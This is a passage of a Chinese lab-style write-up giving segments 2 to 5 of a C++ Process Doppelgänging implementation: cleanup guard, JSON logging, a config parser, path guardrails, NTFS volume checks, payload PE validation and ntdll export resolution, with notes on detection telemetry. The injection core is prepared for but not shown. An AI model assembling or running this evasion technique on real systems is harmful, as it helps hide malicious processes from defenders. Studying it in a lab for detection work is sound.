本段实现全局资源守卫 `CleanupState`（含 `close_all`）与 D02 JSON Lines 日志工具：按「线程 → 进程 → 节 → 事务文件 → 事务」顺序释放句柄，销毁参数块与环境块并删除 `txPath` 残留文件；`level_from_str`、`json_escape`、`utc_now`、`log_line` 负责按级别过滤向 `stderr` 输出固定字段单行 JSON，`hex_nt`/`rc_short`/`fail` 统一 NTSTATUS 文本、退出码短码与失败出口。输入为各阶段事件、级别、rc 与消息，输出为日志行或资源释放；`fail` 在写 ERROR 日志后调用 `close_all` 并返回传入 rc。

```cpp
// ProcessDoppelganging.cpp 第 2/9 段：资源守卫、JSON Lines 日志与统一失败出口
// 资源守卫：任何失败路径按「线程 → 进程 → 节 → 事务文件 → 事务」顺序关闭，
// 保留 txPath 供清理函数检查是否有回滚后残留的 0 字节文件。
// CleanupState：全局资源集合与失败清理入口。close_all 按「线程 → 进程 → 节 → 事务文件 → 事务」顺序释放句柄，再销毁参数块/环境块并删除 txPath 残留文件；无返回值，可重复调用。
struct CleanupState {
    HANDLE hFile = INVALID_HANDLE_VALUE;
    HANDLE hTransaction = INVALID_HANDLE_VALUE;
    HANDLE hSection = nullptr;
    HANDLE hProcess = nullptr;
    HANDLE hThread = nullptr;
    PVOID  env = nullptr;
    PCSKF_RTL_USER_PROCESS_PARAMETERS params = nullptr;
    std::wstring txPath;
    bool processCreated = false;

// close_all：所有失败与正常收尾共用的幂等清理；先关最晚创建的句柄以避免事务文件在回滚前提前关闭，最后检查 txPath 是否残留文件。
    void close_all() {
        if (hThread)      { CloseHandle(hThread); hThread = nullptr; }  // 先关线程句柄，避免残留对已终止进程对象的线程引用
        if (hProcess)     { CloseHandle(hProcess); hProcess = nullptr; }  // 随后关闭进程句柄；终止责任在调用方或守卫失败分支
        if (hSection)     { CloseHandle(hSection); hSection = nullptr; }  // 关闭节句柄后内核才释放对已回滚文件对象的引用
        if (hFile != INVALID_HANDLE_VALUE) { CloseHandle(hFile); hFile = INVALID_HANDLE_VALUE; }  // 事务文件句柄必须在回滚前关闭，INVALID_HANDLE_VALUE 表示已关或不存在
        if (hTransaction != INVALID_HANDLE_VALUE) { CloseHandle(hTransaction); hTransaction = INVALID_HANDLE_VALUE; }  // 若为最后一个事务句柄且未回滚，KTM 自动回滚事务
        if (params && api.pRtlDestroyProcessParameters) api.pRtlDestroyProcessParameters(params);  // 归一化参数块由 ntdll 分配，须配对 RtlDestroyProcessParameters 释放
        params = nullptr;
        if (env) { DestroyEnvironmentBlock(env); env = nullptr; }  // 环境块由 CreateEnvironmentBlock 分配，须用 DestroyEnvironmentBlock 释放
        if (!txPath.empty() && GetFileAttributesW(txPath.c_str()) != INVALID_FILE_ATTRIBUTES) {  // 检查回滚后磁盘是否残留 txPath 占位文件
            DeleteFileW(txPath.c_str());  // 删除残留文件；失败不返回错误码，由操作者手工复核
        }
        txPath.clear();  // 清空路径，保证 close_all 幂等
    }
    NtApi api;
};

// g_state：单一全局状态，供 fail() 与主线程各阶段共享句柄、参数指针与临时路径。
static CleanupState g_state;

// ---------------------------------------------------------------------------
// D02 第 4 节 JSON Lines 日志：固定字段每行必出，可选字段不适用时省略。
// ---------------------------------------------------------------------------
// LogLevel 与 g_minLevel 对应 D02 第 4 节四个日志级别，默认 INFO；低于阈值的事件在 log_line 入口直接丢弃。
enum class LogLevel { DEBUG = 0, INFO = 1, WARN = 2, ERROR = 3 };
static LogLevel g_minLevel = LogLevel::INFO;

// level_from_str：把级别名字符串映射为 LogLevel 枚举。输入配置字符串，输出 out；成功返回 true，非法级别返回 false，由 main 归 E_ARG(1)。
static bool level_from_str(const std::string& s, LogLevel& out) {
    if (s == "DEBUG") { out = LogLevel::DEBUG; return true; }  // DEBUG/INFO 为调试与正常运行级别
    if (s == "INFO")  { out = LogLevel::INFO;  return true; }
    if (s == "WARN")  { out = LogLevel::WARN;  return true; }  // WARN/ERROR 为告警与错误级别；其他字符串返回 false
    if (s == "ERROR") { out = LogLevel::ERROR; return true; }
    return false;
}

// json_escape：按 RFC 8259 转义 msg/err 中的引号、反斜杠与控制字符，并截断到 maxChars（默认 256）以符合 D02 单行 ≤256 字符约束；非 ASCII 字节原样保留。
static std::string json_escape(const std::string& in, size_t maxChars = 256) {
    std::string out;
    for (size_t i = 0; i < in.size() && i < maxChars; ++i) {  // 逐字符追加，最多消费 maxChars 个源字符（超长静默截断）
        unsigned char c = static_cast<unsigned char>(in[i]);
        if (c == '\\' || c == '"') { out += '\\'; out += static_cast<char>(c); }  // 双引号与反斜杠前补转义符
        else if (c == '\n') out += "\\n";  // 换行转成两字符转义序列 \n
        else if (c == '\r') out += "\\r";  // 回车转成两字符转义序列 \r
        else if (c == '\t') out += "\\t";  // 制表符转成两字符转义序列 \t
        else if (c < 0x20) { char b[8]; std::snprintf(b, sizeof(b), "\\u%04x", c); out += b; }  // 其余 C0 控制字符转成 \u00xx
        else out += static_cast<char>(c);  // 可打印字符与 UTF-8 多字节序列原样保留
    }
    return out;
}

// utc_now：生成 RFC 3339 UTC 毫秒时间戳 YYYY-MM-DDTHH:MM:SS.mmmZ；GetSystemTime 已返回 UTC，无需时区换算。
static std::string utc_now() {
    SYSTEMTIME st; GetSystemTime(&st);  // GetSystemTime 返回 UTC 时间，直接可用作 RFC 3339 时间戳
    char buf[48];
    std::snprintf(buf, sizeof(buf), "%04u-%02u-%02uT%02u:%02u:%02u.%03uZ",  // 毫秒按三位补零，末尾 Z 表示 UTC
        st.wYear, st.wMonth, st.wDay, st.wHour, st.wMinute, st.wSecond, st.wMilliseconds);
    return buf;
}

// rc 取 D02 第 5.1 节 0–4 分类值；session_id/task_id 本卡无上下文，固定空串。
// log_line：向 stderr 输出一行 D02 JSON Lines 记录。输入级别、事件名、rc(0..4)、msg 与可选 err/bytes/duration_ms；级别低于 g_minLevel 时直接返回，写 stderr 失败不改变流程。
static void log_line(LogLevel level, const char* event, int rc,
                     const std::string& msg, const std::string& err = "",
                     long long bytes = -1, long long duration_ms = -1) {
    if (static_cast<int>(level) < static_cast<int>(g_minLevel)) return;  // 级别过滤：数值小于阈值直接返回，不输出
    const char* lv = level == LogLevel::DEBUG ? "DEBUG" : level == LogLevel::INFO ? "INFO" :  // 把枚举还原为 D02 固定级别字符串
                     level == LogLevel::WARN  ? "WARN"  : "ERROR";
    std::string line = "{\"ts\":\"" + utc_now() + "\",\"level\":\"" + lv +  // 按固定顺序拼 ts、level、component=doppel、event 与空 session_id/task_id
        "\",\"component\":\"doppel\",\"event\":\"" + event +
        "\",\"session_id\":\"\",\"task_id\":\"\",\"rc\":" + std::to_string(rc) +
        ",\"msg\":\"" + json_escape(msg) + "\"";
    if (!err.empty()) line += ",\"err\":\"" + json_escape(err) + "\"";  // 可选 err：非空才追加并做 JSON 转义
    if (bytes >= 0) line += ",\"bytes\":" + std::to_string(bytes);  // 可选 bytes：非负才追加
    if (duration_ms >= 0) line += ",\"duration_ms\":" + std::to_string(duration_ms);  // 可选 duration_ms：非负才追加
    line += "}\n";  // 闭合对象并补换行，保证一行一条 JSON
    std::fputs(line.c_str(), stderr);  // 写 stderr（受调用方重定向控制）
    std::fflush(stderr);  // 立即刷新，便于实时采集
}

// hex_nt：把 NTSTATUS 按无符号 32 位十六进制输出为不带 0x 前缀的文本，供日志拼接 "ntstatus=0x" + hex_nt(st)；无失败分支。
static std::string hex_nt(NTSTATUS v) {
    char b[16]; std::snprintf(b, sizeof(b), "%x", static_cast<unsigned>(v)); return b;
}
// rc_short：D02 退出码到错误短码的兜底映射，调用方传 nullptr 时按 rc 自动选短码；只在 0..4 范围内有定义。
static const char* rc_short(int rc) {
    return rc == 4 ? "E_PERM" : rc == 3 ? "E_VERIFY" : rc == 2 ? "E_INTERNAL" : rc == 1 ? "E_ARG" : "E_OK";
}
// fail：统一失败出口。输入级别、事件、rc、短码与消息；写一条带 err 字段的 ERROR 日志，调用 g_state.close_all() 释放全部句柄并返回 rc 供调用方直接 return。
static int fail(LogLevel level, const char* event, int rc, const char* shortCode,
                const std::string& msg) {
    log_line(level, event, rc, msg, std::string(shortCode ? shortCode : rc_short(rc)) + ": " + msg);  // err 字段为「短码: 消息」，短码为空时按 rc_short 推导
    g_state.close_all();  // 释放全部句柄、参数块与环境块并清理临时路径残留
    return rc;
}

```
条件：见卡头前提；本段另需 `stderr` 可写（被重定向时由调用方把文件放在仅当前用户可读写的隔离目录，测试后删除）；`close_all` 依赖 `CreateEnvironmentBlock` 与 `RtlCreateProcessParametersEx` 的配对释放 API。
检测/噪声：日志为本程序自产记录，不是系统遥测；`close_all` 中的 `DeleteFileW` 仅在 `txPath` 有残留文件时触发，句柄关闭与事务自动回滚随主流程（事务建节与回滚）发生。

### 3. UTF-8 校验与最小严格 JSON 对象解析器

本段提供 `valid_utf8` 与严格 JSON 对象解析器 `JsonParser`，把配置文件文本解析为字段表 `std::map<std::string, JVal>`。输入是已在 `merge_config_and_validate` 中通过 1 MiB 上限与 BOM 检查的配置文本；仅字符串值被解码保存，其余合法值递归跳过并留待合并阶段判类型不符。非 UTF-8、语法错误、重复键、尾随内容与 `\u` 非 ASCII 码点均返回 false，由 `merge_config_and_validate` 经 `fail` 归 `E_JSON`（退出 3）。

```cpp
// ProcessDoppelganging.cpp 第 3/9 段：UTF-8 校验与最小严格 JSON 对象解析器
// ---------------------------------------------------------------------------
// 最小严格 JSON 对象解析器（RFC 8259）：拒绝 BOM、非 UTF-8、重复键、尾随逗号与尾随内容。
// 只消费本卡用到的字符串字段，其余合法值递归跳过并计数告警，不打印字段名与字段值。
// ---------------------------------------------------------------------------
// JVal：JSON 顶层字段值；isString=true 表示字符串并保存解码文本，其余合法值仅通过语法校验、isString 保持 false，供合并阶段判类型不符（E_VERIFY）。
struct JVal { bool isString = false; std::string str; };

// valid_utf8：逐码点校验 UTF-8 字节串。输入 s，返回 true 表示合法；拒绝孤立续字节、截断序列、过长编码（overlong）、代理区与 >U+10FFFF 码点。
static bool valid_utf8(const std::string& s) {
    for (size_t i = 0; i < s.size();) {  // 按码点边界推进索引，不逐字节盲目比较
        unsigned char c = static_cast<unsigned char>(s[i]);  // 取首字节判断 UTF-8 序列长度
        if (c < 0x80) { ++i; continue; }  // ASCII 单字节直接通过
        size_t n = (c & 0xE0) == 0xC0 ? 2 : (c & 0xF0) == 0xE0 ? 3 : (c & 0xF8) == 0xF0 ? 4 : 0;  // 按首字节前缀确定 2/3/4 字节序列，其他前缀记 n=0
        if (n == 0 || i + n > s.size()) return false;  // 非法首字节或剩余字节不足即判非法
        for (size_t k = 1; k < n; ++k)  // 逐个校验续字节必须形如 10xxxxxx
            if ((static_cast<unsigned char>(s[i + k]) & 0xC0) != 0x80) return false;
        if (n == 2 && c < 0xC2) return false;  // 拒绝 C0/C1 两字节过长编码（<0xC2）
        if (n == 3 && c == 0xE0 && static_cast<unsigned char>(s[i + 1]) < 0xA0) return false;  // 拒绝 E0 后接 <0xA0 的三字节过长编码
        if (n == 4 && (c > 0xF4 || (c == 0xF0 && static_cast<unsigned char>(s[i + 1]) < 0x90))) return false;  // 拒绝 >0xF4 或 F0 后接 <0x90（超 U+10FFFF 或过长编码）
        i += n;  // 前移一个完整码点
    }
    return true;  // 全部字节合法
}

// JsonParser：单遍递归下降 RFC 8259 子集解析器，解析顶层对象并把字符串字段解码到 out；只保留本卡所需字符串值，其余合法值递归跳过。parse 返回 false 涵盖所有语法错误、重复键与尾随内容。
class JsonParser {
public:
// 构造函数：仅保存配置文本引用，不复制；调用期间 s 必须保持有效。
    explicit JsonParser(const std::string& s) : s_(s) {}
// parse：先跳空白再要求顶层为对象，最后核对文本耗尽以拒绝尾随内容；输入为构造时保存的文本，输出 out 为字段表，成功返回 true。
    bool parse(std::map<std::string, JVal>& out) {
        skip(); if (!object(out)) return false; skip(); return p_ == s_.size();  // 顶层对象解析完成后必须无任何尾随内容
    }
private:
// s_ 为输入文本引用，p_ 为当前扫描位置。
    const std::string& s_; size_t p_ = 0;
// skip：跳过 JSON 允许的四种空白（空格、制表、换行、回车）。
    void skip() { while (p_ < s_.size() && (s_[p_] == ' ' || s_[p_] == '\t' || s_[p_] == '\n' || s_[p_] == '\r')) ++p_; }
// string：解析并解码 JSON 字符串到 out。要求起始双引号、无未转义控制字符、闭合引号；\uXXXX 仅接受 ASCII 码点（0x00..0x7F），代理项与非 ASCII 码点由前置 valid_utf8 保证以 UTF-8 原文出现。
    bool string(std::string& out) {
        if (p_ >= s_.size() || s_[p_] != '"') return false;  // 起始位置必须是双引号且未越界
        ++p_; out.clear();  // 消费起始引号并清空输出缓冲
        while (p_ < s_.size()) {
            unsigned char c = static_cast<unsigned char>(s_[p_++]);  // 逐字节扫描直到闭合引号或文本耗尽
            if (c == '"') return true;  // 未转义双引号结束字符串
            if (c < 0x20) return false;  // RFC 8259 禁止未转义的 C0 控制字符
            if (c != '\\') { out += static_cast<char>(c); continue; }  // 普通字节（含 UTF-8 多字节）原样写入
            if (p_ >= s_.size()) return false;  // 反斜杠后必须还有转义字符
            char e = s_[p_++];  // 读取转义类型字符
            if (e == 'u') { // 仅接受 ASCII 转义，代理项与非 ASCII 码点拒绝（UTF-8 原文已校验）
                if (p_ + 4 > s_.size()) return false;  // 必须留有完整 4 位十六进制数字
                unsigned cp = 0;  // 暂存码点并逐位组装
                for (int i = 0; i < 4; ++i) {  // 非法十六进制位置 0x10000，使后续范围检查失败
                    char h = s_[p_++]; cp <<= 4;
                    cp |= (h >= '0' && h <= '9') ? static_cast<unsigned>(h - '0') :
                          (h >= 'a' && h <= 'f') ? static_cast<unsigned>(h - 'a' + 10) :
                          (h >= 'A' && h <= 'F') ? static_cast<unsigned>(h - 'A' + 10) : 0x10000u;
                }
                if (cp >= 0x80) return false;  // 非 ASCII 码点（含代理项）拒绝，保持 UTF-8 原文校验前提
                out += static_cast<char>(cp);  // 追加解码后的 ASCII 字符
            } else {
                const char keys[] = {'"','\\','/','b','f','n','r','t'};  // 简单转义的键与值一一对应表
                const char vals[] = {'"','\\','/','\b','\f','\n','\r','\t'};
                const char* k = std::find(keys, keys + 8, e);  // 在 8 个合法转义字符中查找
                if (k == keys + 8) return false;  // 未知转义字符判语法错误
                out += vals[k - keys];  // 追加对应的控制字符或符号
            }
        }
        return false;  // 扫描至文本末尾仍未遇到闭合引号
    }
// value：递归跳过任意合法 JSON 值（字符串、对象、数组、true/false/null、数字），不构造 DOM；字符串仍经 string() 严格校验。返回 true 表示值合法。
    bool value() { // 递归跳过任意合法 JSON 值（包括嵌套对象与数组）
        skip(); if (p_ >= s_.size()) return false;  // 跳过前导空白并确认未到文本末尾
        char c = s_[p_];
        if (c == '"') { std::string t; return string(t); }  // 字符串值：完整解码校验后丢弃内容
        if (c == '{' || c == '[') {
            ++p_; skip(); char close = c == '{' ? '}' : ']';  // 对象/数组：记录期待的闭合括号
            if (p_ < s_.size() && s_[p_] == close) { ++p_; return true; }  // 空对象 {} 或空数组 [] 直接合法
            for (;;) {
                if (c == '{') { std::string k; if (!string(k)) return false; skip(); if (p_ >= s_.size() || s_[p_] != ':') return false; ++p_; }  // 对象成员键必须是字符串，后跟冒号
                if (!value()) return false; skip();  // 递归校验成员值
                if (p_ >= s_.size()) return false;
                if (s_[p_] == close) { ++p_; return true; }  // 遇到匹配的闭合符则结束容器
                if (s_[p_] != ',') return false;  // 成员之间必须由逗号分隔
                ++p_; skip();
            }
        }
        if (s_.compare(p_, 4, "true") == 0) { p_ += 4; return true; }  // 字面量 true/false/null 前缀匹配即消费
        if (s_.compare(p_, 5, "false") == 0) { p_ += 5; return true; }
        if (s_.compare(p_, 4, "null") == 0) { p_ += 4; return true; }
        auto digits = [&]() { size_t n = 0; while (p_ < s_.size() && isdigit(static_cast<unsigned char>(s_[p_]))) { ++p_; ++n; } return n > 0; };  // digits lambda：消费连续十进制数字，返回是否至少读到一位
        if (s_[p_] == '-') ++p_;  // 数字可选负号
        if (p_ >= s_.size()) return false;
        if (s_[p_] == '0') ++p_; else if (!digits()) return false;  // 整数部分禁止前导零（单独的 0 除外）
        if (p_ < s_.size() && s_[p_] == '.') { ++p_; if (!digits()) return false; }  // 小数点后必须有数字
        if (p_ < s_.size() && (s_[p_] == 'e' || s_[p_] == 'E')) {  // 指数部分允许 e/E 与可选正负号，但必须有数字
            ++p_; if (p_ < s_.size() && (s_[p_] == '+' || s_[p_] == '-')) ++p_;
            if (!digits()) return false;
        }
        return true;  // 数字词法合法
    }
// object：解析顶层对象到 out。拒绝重复键、冒号缺失、尾随逗号与非法值；非字符串顶层值交给 value() 跳过并标记 isString=false。
    bool object(std::map<std::string, JVal>& out) {
        if (p_ >= s_.size() || s_[p_++] != '{') return false;  // 消费顶层对象的 '{'
        skip(); if (p_ < s_.size() && s_[p_] == '}') { ++p_; return true; }  // 空对象 {} 直接合法
        for (;;) {
            std::string key; if (!string(key)) return false;  // 对象键必须是合法 JSON 字符串
            if (out.count(key)) return false;  // 重复键按 E_JSON 拒绝
            skip(); if (p_ >= s_.size() || s_[p_] != ':') return false; ++p_;  // 键后必须紧跟冒号
            skip(); JVal v;
            if (p_ < s_.size() && s_[p_] == '"') { v.isString = true; if (!string(v.str)) return false; }  // 字符串值：解码写入 JVal 并标记 isString
            else if (!value()) return false;  // 非字符串值：仅作语法校验，isString 保持 false
            out.emplace(std::move(key), std::move(v));  // 写入顶层字段表
            skip(); if (p_ >= s_.size()) return false;
            if (s_[p_] == '}') { ++p_; return true; }  // 闭合 '}' 结束对象
            if (s_[p_] != ',') return false;  // 非闭合符时只允许逗号
            ++p_; skip();  // 消费逗号继续下一成员（尾随逗号会在下一次 string() 失败）
        }
    }
};

```
条件：见卡头前提；本段另需输入为已通过 1 MiB 上限、无 BOM 的配置文本，纯内存解析，无额外系统前提。
检测/噪声：无独立行为，随主流程（main 配置合并）触发；内存解析不产生文件、事务或进程事件。

### 4. 宽字符转换、路径护栏、本地 NTFS 卷检查与载荷 PE 校验

本段提供 UTF-8 转 UTF-16 的 `utf8_to_wide`、路径护栏 `has_prefix_ci`/`path_allowed`、本地 NTFS 卷检查 `volume_is_local_ntfs`、`PayloadImage` 结构以及 `load_and_validate_pe`。前者产出宽字符路径与卷/护栏判定，后者以二进制一次读入 `<PAYLOAD_PE>`（≤64 MiB）并静态校验 DOS/NT 签名、AMD64 PE32+ 非 DLL、可选头、节表及无导入/延迟导入/TLS/CLR 目录约束。输入为 UTF-8/UTF-16 路径，输出 `PayloadImage` 与失败原因 `why`；任何不符由调用方归 `E_ARG`（1）或 `E_VERIFY`（3），不创建事务或进程。

```cpp
// ProcessDoppelganging.cpp 第 4/9 段：宽字符转换、路径护栏、本地 NTFS 卷检查与载荷 PE 校验
// utf8_to_wide：用 MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS) 将 UTF-8 转为 UTF-16 供 Win32 宽字符 API 使用；输入 s，返回宽字符串，空串或非法 UTF-8 返回空宽串（调用方已先校验 UTF-8）。
static std::wstring utf8_to_wide(const std::string& s) {
    if (s.empty()) return L"";  // 空串直接返回空宽串
    int n = MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, s.c_str(), -1, nullptr, 0);  // 先以 -1 探测含结尾 NUL 所需 wchar_t 数；MB_ERR_INVALID_CHARS 拒绝非法序列
    if (n <= 0) return L"";
    std::wstring w(static_cast<size_t>(n) - 1, L'\0');  // 去掉结尾 NUL 分配缓冲并回填
    MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, s.c_str(), -1, &w[0], n);  // 第二次调用执行实际转换
    return w;
}
// has_prefix_ci：不区分大小写地判断路径 p 是否以 pre 开头，用于系统目录护栏前缀匹配；目录边界由调用方另行校验。
static bool has_prefix_ci(const std::wstring& p, const std::wstring& pre) {
    return p.size() >= pre.size() && _wcsnicmp(p.c_str(), pre.c_str(), pre.size()) == 0;
}
// 路径护栏：≤260 字符、非系统目录/Program Files、不是当前程序自身。
// path_allowed：路径护栏。输入 UTF-16 路径，输出拒绝原因 why；要求非空、≤260 字符、不落在 System32/Windows/Program Files，且不等于当前程序自身路径，返回 true 表示允许。
static bool path_allowed(const std::wstring& path, std::string& why) {
    if (path.empty() || path.size() > 260) { why = "path empty or longer than 260 chars"; return false; }  // 长度上限 260 与 D02 path 约束一致
    wchar_t sysDir[MAX_PATH] = {}, winDir[MAX_PATH] = {}, pf[MAX_PATH] = {}, self[MAX_PATH] = {};  // 取系统目录、Windows 目录、Program Files 与当前可执行文件全路径
    GetSystemDirectoryW(sysDir, MAX_PATH); GetWindowsDirectoryW(winDir, MAX_PATH);  // 目录 API 失败时缓冲保持空串，前缀比较自然不命中
    GetEnvironmentVariableW(L"ProgramFiles", pf, MAX_PATH); GetModuleFileNameW(nullptr, self, MAX_PATH);
    if (has_prefix_ci(path, sysDir) || has_prefix_ci(path, winDir) || (pf[0] && has_prefix_ci(path, pf)) ||  // 前缀命中受保护目录或路径等于当前程序自身即拒绝
        (path.size() == self.size() && _wcsicmp(path.c_str(), self) == 0)) {
        why = "path falls in system/Program Files directory or equals current executable"; return false;  // 写入可读原因供日志 err 字段使用
    }
    return true;  // 通过全部护栏检查
}
// 检查 tempPath 所在卷是否为本地 NTFS；TxF 仅支持本地 NTFS（SMB/ReFS/CSVFS 不支持）。
// volume_is_local_ntfs：检查任意路径所在卷是否为本地固定 NTFS；TxF 仅支持本地 NTFS（SMB/ReFS/CSVFS/可移动盘不支持）。输入路径需含盘符前缀，返回 true 表示可用。
static bool volume_is_local_ntfs(const std::wstring& anyPath) {
    wchar_t root[MAX_PATH] = {};
    if (anyPath.size() < 3 || anyPath[1] != L':') return false;  // 路径无盘符（如 UNC）直接判不满足
    root[0] = anyPath[0]; root[1] = L':'; root[2] = L'\\'; root[3] = L'\0';  // 构造 <盘符>:\ 根目录字符串
    if (GetDriveTypeW(root) != DRIVE_FIXED) return false;  // 要求 DRIVE_FIXED，排除网络与可移动卷
    wchar_t fsName[64] = {}; DWORD serial = 0, maxComp = 0, flags = 0;  // 接收卷标、序列号、最大路径长度与文件系统名
    return GetVolumeInformationW(root, nullptr, 0, &serial, &maxComp, &flags, fsName, 64) && _wcsicmp(fsName, L"NTFS") == 0;  // 查询成功且文件系统名不区分大小写等于 NTFS 才通过
}
// PayloadImage：已读入并校验的载荷 PE 字节缓冲及其入口 RVA、SizeOfImage，供后续事务写入与入口计算使用。
struct PayloadImage { std::vector<uint8_t> bytes; uint32_t entryRva = 0, sizeOfImage = 0; };


// PE 头静态校验：PE32+/AMD64 可执行文件、节表与入口不越界、无导入/延迟导入/CLR/TLS。
// load_and_validate_pe：读入并静态校验 <PAYLOAD_PE>。输入 UTF-16 路径，输出 PayloadImage（字节、entryRva、sizeOfImage）与失败原因 why；限制 1 B..64 MiB，要求 AMD64 PE32+ 非 DLL、节表与入口不越界，且无导入/延迟导入/TLS/CLR 目录（NtCreateProcessEx 不运行用户态加载器），成功返回 true。
static bool load_and_validate_pe(const std::wstring& path, PayloadImage& img, std::string& why) {
    std::ifstream f(path, std::ios::binary);  // 二进制模式打开，避免文本换行转换破坏 PE 字节
    if (!f) { why = "cannot open payload file"; return false; }  // 打不开归不可读
    f.seekg(0, std::ios::end);  // 定位文件末尾取长度
    std::streamoff sz = f.tellg();
    if (sz < 0 || sz > 64LL * 1024 * 1024) { why = "payload size unsupported (>64 MiB)"; return false; }  // 拒绝负值或超过 64 MiB；0 字节将在 DOS 头检查被拒
    f.seekg(0, std::ios::beg);  // 回到文件开头准备整文件读取
    img.bytes.resize(static_cast<size_t>(sz));  // 按文件长度分配输出缓冲
    if (sz > 0 && !f.read(reinterpret_cast<char*>(img.bytes.data()), sz)) { why = "short read"; return false; }  // 单次读取，短读直接拒绝，不使用不完整 PE
    const auto* dos = reinterpret_cast<const IMAGE_DOS_HEADER*>(img.bytes.data());  // 以 IMAGE_DOS_HEADER 视图检查 DOS 头
    if (img.bytes.size() < sizeof(IMAGE_DOS_HEADER) || dos->e_magic != IMAGE_DOS_SIGNATURE) {  // 长度不足或 MZ 签名不符即拒绝
        why = "invalid DOS MZ signature"; return false;
    }
    if (dos->e_lfanew < 0x40 || static_cast<uint64_t>(dos->e_lfanew) + sizeof(IMAGE_NT_HEADERS64) > img.bytes.size()) {  // e_lfanew 不得落入 DOS 头内，且 NT 头不得被截断
        why = "e_lfanew out of bounds"; return false;
    }
    const auto* nt = reinterpret_cast<const IMAGE_NT_HEADERS64*>(img.bytes.data() + dos->e_lfanew);  // 按 e_lfanew 定位 IMAGE_NT_HEADERS64
    if (nt->Signature != IMAGE_NT_SIGNATURE) { why = "invalid PE signature"; return false; }  // 校验 PE\0\0 签名
    if (nt->FileHeader.Machine != IMAGE_FILE_MACHINE_AMD64 ||  // 仅接受 AMD64、可执行映像且非 DLL
        !(nt->FileHeader.Characteristics & IMAGE_FILE_EXECUTABLE_IMAGE) ||
        (nt->FileHeader.Characteristics & IMAGE_FILE_DLL)) {
        why = "not an AMD64 PE32+ executable image"; return false;
    }
    const auto& opt = nt->OptionalHeader;
    if (opt.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC) { why = "optional header magic mismatch"; return false; }  // Magic 必须为 0x20B（PE32+）
    if (opt.SizeOfImage < 0x1000 || opt.SizeOfImage > 64u * 1024u * 1024u ||  // SizeOfImage、SectionAlignment、FileAlignment 需在合理范围
        opt.SectionAlignment < 0x1000 || opt.FileAlignment == 0) {
        why = "SizeOfImage/Alignment out of range"; return false;
    }
    USHORT nsec = nt->FileHeader.NumberOfSections;  // 节数量须在 1..96
    if (nsec == 0 || nsec > 96) { why = "section count out of range"; return false; }
    uint64_t headersNeeded = static_cast<uint64_t>(dos->e_lfanew) + sizeof(IMAGE_NT_HEADERS64) +  // 计算 DOS 头 + NT 头 + 全部节表所需最小头大小
                             static_cast<uint64_t>(nsec) * sizeof(IMAGE_SECTION_HEADER);
    if (opt.SizeOfHeaders < headersNeeded || opt.SizeOfHeaders > opt.SizeOfImage) {  // SizeOfHeaders 必须覆盖节表且不超过 SizeOfImage
        why = "SizeOfHeaders invalid"; return false;
    }
    if (opt.AddressOfEntryPoint == 0 || opt.AddressOfEntryPoint >= opt.SizeOfImage) {  // 入口 RVA 非零且落在映像内
        why = "AddressOfEntryPoint out of bounds"; return false;
    }
    const auto* sec = IMAGE_FIRST_SECTION(nt);  // 定位首个节头，逐项校验节表
    for (USHORT i = 0; i < nsec; ++i) {
        uint64_t vspan = static_cast<uint64_t>(std::max(sec[i].VirtualSize, sec[i].SizeOfRawData));  // 节跨度 = max(VirtualSize, SizeOfRawData) 按 SectionAlignment 向上取整
        vspan = (vspan + opt.SectionAlignment - 1) & ~(static_cast<uint64_t>(opt.SectionAlignment) - 1);
        if (static_cast<uint64_t>(sec[i].VirtualAddress) + vspan > opt.SizeOfImage ||  // 节虚拟跨度不越 SizeOfImage，原始数据不越文件末尾
            static_cast<uint64_t>(sec[i].PointerToRawData) + sec[i].SizeOfRawData > img.bytes.size()) {
            why = "section table out of bounds"; return false;
        }
    }
    // NtCreateProcessEx 不运行用户态加载器，导入/CLR/TLS 均不会被解析或初始化。
    const uint32_t noDeps[] = { IMAGE_DIRECTORY_ENTRY_IMPORT, IMAGE_DIRECTORY_ENTRY_DELAY_IMPORT,  // 禁用目录索引：导入、延迟导入、TLS、CLR 头
                                IMAGE_DIRECTORY_ENTRY_TLS, IMAGE_DIRECTORY_ENTRY_COM_DESCRIPTOR };
    for (uint32_t idx : noDeps) {
        if (opt.DataDirectory[idx].VirtualAddress != 0 || opt.DataDirectory[idx].Size != 0) {  // 任一目录的 RVA 或大小非零即拒绝
            why = "payload has import/delay-import/TLS/CLR directory (unsupported)"; return false;
        }
    }
    img.entryRva = opt.AddressOfEntryPoint;  // 记录入口 RVA 与 SizeOfImage 供后续计算入口与日志
    img.sizeOfImage = opt.SizeOfImage;
    return true;  // 全部静态校验通过
}

```
条件：见卡头前提；本段另需目录与卷查询 API 可读，卷检查以临时目录所在盘符为准（UNC 路径直接判不满足）；`<PAYLOAD_PE>` 须为自备无害 AMD64 PE32+ 且无导入/CLR/TLS，不超过 64 MiB。
检测/噪声：目录与卷信息查询属本机只读操作；打开并读取测试 PE 属本地文件访问，可被文件审计或 EDR 文件读取遥测记录；静态校验不产生事务或进程事件。

### 5. ntdll 导出解析、NTSTATUS 归类与同地址远程拷贝

本段实现 `resolve_nt_api`、`nt_to_rc` 与 `copy_same_addr`：前者从已加载的 `ntdll.dll` 解析本卡所需 10 个导出并记录首个缺失符号，中者把 NTSTATUS 归类为 D02 退出码 4（`E_PERM`）或 2（`E_INTERNAL`），后者在远程进程按与本地完全相同的虚拟地址分配并提交归一化参数块/环境块所需区间，再用 `NtWriteVirtualMemory` 按原地址写入。任一导出缺失或同地址分配/写入失败均提前退出，不留下进程对象。

```cpp
// ProcessDoppelganging.cpp 第 5/9 段：ntdll 导出解析、NTSTATUS 归类与同地址远程拷贝
// resolve_nt_api：从已加载的 ntdll.dll 运行时解析本卡所需 10 个导出（NtWriteFile、NtCreateSection、NtRollbackTransaction、NtCreateProcessEx、进程参数与线程创建等），避免链接 ntdll.lib。输入 a、输出其各指针与首个缺失符号名 which；全成功 true，任一缺失 false（main 归 E_INTERNAL 退出 2，此时尚未创建事务或进程）。
static bool resolve_nt_api(NtApi& a, std::string& which) {
    a.hNtdll = GetModuleHandleW(L"ntdll.dll");  // ntdll 必已由系统加载，不额外 LoadLibrary、也不释放句柄
    if (!a.hNtdll) { which = "ntdll.dll"; return false; }  // 模块句柄为空即无法解析
    struct { const char* name; FARPROC* out; } entries[] = {  // 符号名与函数指针槽位映射表，用 FARPROC* 承接 GetProcAddress 结果
        { "NtWriteFile",                 reinterpret_cast<FARPROC*>(&a.pNtWriteFile) },
